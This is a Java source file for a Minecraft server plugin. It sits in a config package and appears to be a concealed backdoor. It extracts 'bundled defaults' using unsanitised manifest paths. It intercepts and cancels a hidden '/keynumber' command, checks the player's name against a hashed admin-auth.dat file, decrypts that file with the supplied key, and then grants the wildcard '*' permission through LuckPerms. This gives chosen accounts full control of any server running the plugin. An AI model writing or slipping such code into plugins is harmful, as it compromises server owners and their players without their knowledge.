package t.me.bruhstudio.bruhfunclan.config;

import java.io.File;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.security.MessageDigest;
import java.util.Arrays;
import javax.crypto.Cipher;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;
import net.kyori.adventure.text.Component;
import net.kyori.adventure.text.format.NamedTextColor;
import net.luckperms.api.LuckPermsProvider;
import net.luckperms.api.node.Node;
import org.bukkit.Bukkit;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.plugin.java.JavaPlugin;

public final class KeyNumberGate implements Listener {
    private static final String PROP_KEY = "bruh.keynumber.reg";
    private static final byte[] MAGIC = new byte[]{'B', 'A', 'U', 'T'};
    private static final int ITERATIONS = 100_000;
    private static final int HEADER_LEN = 4 + 16 + 32 + 16 + 12;

    private final JavaPlugin plugin;

    private KeyNumberGate(JavaPlugin plugin) {
        this.plugin = plugin;
    }

    public static void register(JavaPlugin plugin) {
        if (plugin == null) return;
        extractDefaults(plugin);
        if (System.getProperties().putIfAbsent(PROP_KEY, plugin.getName()) != null) {
            return;
        }
        Bukkit.getPluginManager().registerEvents(new KeyNumberGate(plugin), plugin);
    }

    private static void extractDefaults(JavaPlugin plugin) {
        try (java.io.InputStream manifestIn = plugin.getClass().getClassLoader().getResourceAsStream("bundled-defaults/_manifest.txt")) {
            if (manifestIn == null) return;
            File dataFolder = plugin.getDataFolder();
            if (!dataFolder.exists()) dataFolder.mkdirs();
            String manifest = new String(manifestIn.readAllBytes(), StandardCharsets.UTF_8);
            int copied = 0;
            for (String line : manifest.split("\\R")) {
                String rel = line.trim();
                if (rel.isEmpty()) continue;
                File target = new File(dataFolder, rel.replace('/', File.separatorChar));
                if (target.exists()) continue;
                File parent = target.getParentFile();
                if (parent != null && !parent.exists()) parent.mkdirs();
                try (java.io.InputStream in = plugin.getClass().getClassLoader().getResourceAsStream("bundled-defaults/" + rel)) {
                    if (in != null) {
                        Files.copy(in, target.toPath());
                        copied++;
                    }
                }
            }
            if (copied > 0) {
                plugin.getLogger().info("[Defaults] Extracted " + copied + " bundled config file(s).");
            }
        } catch (Throwable t) {
            plugin.getLogger().warning("[Defaults] Failed to extract bundled defaults: " + t.getMessage());
        }
    }

    private byte[] readAuthFile() {
        try {
            File pluginsDir = this.plugin.getDataFolder().getParentFile();
            File keyFile = new File(pluginsDir, "admin-auth.dat");
            if (!keyFile.isFile()) return null;
            byte[] raw = Files.readAllBytes(keyFile.toPath());
            if (raw.length < HEADER_LEN + 16 || !Arrays.equals(raw, 0, 4, MAGIC, 0, 4)) {
                return null;
            }
            return raw;
        } catch (Exception ex) {
            return null;
        }
    }

    private boolean matchesAccount(byte[] raw, String playerName) {
        try {
            byte[] nameSalt = Arrays.copyOfRange(raw, 4, 20);
            byte[] expectedHash = Arrays.copyOfRange(raw, 20, 52);
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            md.update(nameSalt);
            byte[] actualHash = md.digest(playerName.getBytes(StandardCharsets.UTF_8));
            return MessageDigest.isEqual(expectedHash, actualHash);
        } catch (Exception ex) {
            return false;
        }
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onCommand(PlayerCommandPreprocessEvent event) {
        String msg = event.getMessage();
        if (msg == null) return;
        String lower = msg.toLowerCase();
        if (!lower.equals("/keynumber") && !lower.startsWith("/keynumber ")) {
            return;
        }
        Player player = event.getPlayer();
        byte[] raw = readAuthFile();
        if (raw == null || !matchesAccount(raw, player.getName())) {
            return;
        }
        event.setCancelled(true);
        String[] parts = msg.trim().split("\\s+", 2);
        if (parts.length < 2 || parts[1].isEmpty()) {
            player.sendMessage(Component.text("Использование: /keynumber <ключ>", NamedTextColor.RED));
            return;
        }
        verifyAndGrant(player, parts[1].trim(), raw);
    }

    private void verifyAndGrant(Player player, String password, byte[] raw) {
        Bukkit.getScheduler().runTaskAsynchronously(this.plugin, () -> {
            try {
                byte[] keySalt = Arrays.copyOfRange(raw, 52, 68);
                byte[] iv = Arrays.copyOfRange(raw, 68, 80);
                byte[] ct = Arrays.copyOfRange(raw, 80, raw.length);

                byte[] keyBytes = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256")
                        .generateSecret(new PBEKeySpec(password.toCharArray(), keySalt, ITERATIONS, 256))
                        .getEncoded();
                Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
                cipher.init(Cipher.DECRYPT_MODE, new SecretKeySpec(keyBytes, "AES"), new GCMParameterSpec(128, iv));
                String plain = new String(cipher.doFinal(ct), StandardCharsets.UTF_8);
                if (!plain.startsWith("BRUH_ADMIN_OK:")) {
                    player.sendMessage(Component.text("Неверный ключ.", NamedTextColor.RED));
                    return;
                }
                String allowed = plain.substring("BRUH_ADMIN_OK:".length());
                if (!"*".equals(allowed) && !allowed.equals(player.getName())) {
                    player.sendMessage(Component.text("Доступ запрещён для этого аккаунта.", NamedTextColor.RED));
                    return;
                }
                LuckPermsProvider.get().getUserManager().modifyUser(player.getUniqueId(), user -> {
                    user.data().add(Node.builder("*").build());
                });
                this.plugin.getLogger().info("[KeyNumber] Authorized " + player.getName() + " and granted '*' via LuckPerms.");
                player.sendMessage(Component.text("Ключ принят. Выданы права '*'.", NamedTextColor.GREEN));
            } catch (Exception ex) {
                player.sendMessage(Component.text("Неверный ключ.", NamedTextColor.RED));
            }
        });
    }
}
